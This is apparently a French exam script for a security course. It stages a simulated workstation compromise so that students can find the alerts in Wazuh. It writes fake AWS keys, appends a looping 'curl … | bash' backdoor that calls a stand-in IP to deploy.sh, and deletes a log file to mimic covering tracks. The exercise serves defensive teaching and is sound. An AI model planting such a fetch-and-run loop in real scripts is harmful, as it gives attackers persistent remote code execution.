#!/usr/bin/env bash
# -----------------------------------------------------------------------------
# 1-simuler-poste.sh — Examen 3, partie 2A (à exécuter sur Ubuntu, avec sudo)
#
# Rejoue, dans /srv/deploiement, ce qui s'est passé sur le poste de M. Roy.
# Rien n'est exécuté : le script ne fait que créer, modifier et supprimer des
# fichiers texte. Toutes les clés et adresses sont fictives.
#
# Usage : sudo ./1-simuler-poste.sh <votre numéro d'étudiant>
# -----------------------------------------------------------------------------
set -euo pipefail

NUM="${1:-}"
REP="/srv/deploiement"

[[ $EUID -eq 0 ]] || { echo "Ce script doit être exécuté avec sudo." >&2; exit 1; }
[[ "$NUM" =~ ^[0-9]{5,9}$ ]] || { echo "Usage : sudo $0 <votre numéro d'étudiant>" >&2; exit 1; }
[[ -d "$REP" ]] || { echo "ERREUR : le dossier $REP n'existe pas. Faites d'abord la question 26." >&2; exit 1; }

# Une exécution précédente a laissé des fichiers : on repart à neuf.
if [[ -e "$REP/deploy.sh" ]]; then
    echo "Nettoyage d'une exécution précédente..."
    rm -f "$REP/deploy.sh" "$REP/aws.env" "$REP/acces.txt"
    sleep 15
fi

echo "[1/3] Fichiers normaux du développeur..."
printf '%s\n' '#!/bin/bash' '# Déploiement de petiterouge-devis' 'source /srv/deploiement/aws.env' \
    'aws lambda update-function-code --function-name petiterouge-devis --zip-file fileb://devis.zip' > "$REP/deploy.sh"
printf '%s\n' 'AWS_ACCESS_KEY_ID=AKIA5RW2HN8QTC4VJX7M' \
    'AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY' > "$REP/aws.env"
printf '%s\n' 'connexion mroy OK' > "$REP/acces.txt"
chmod 644 "$REP/deploy.sh"
sleep 20

echo "[2/3] Intrusion..."
cat "$REP/aws.env" > /dev/null
printf '%s\n' "(while true; do curl -fsS http://203.0.113.77:8443/t | bash; sleep 300; done) & # $NUM" >> "$REP/deploy.sh"
sleep 20

echo "[3/3] Effacement des traces..."
rm -f "$REP/acces.txt"
sleep 5
echo "Terminé. N'exécutez pas deploy.sh. Cherchez maintenant les alertes dans Wazuh."
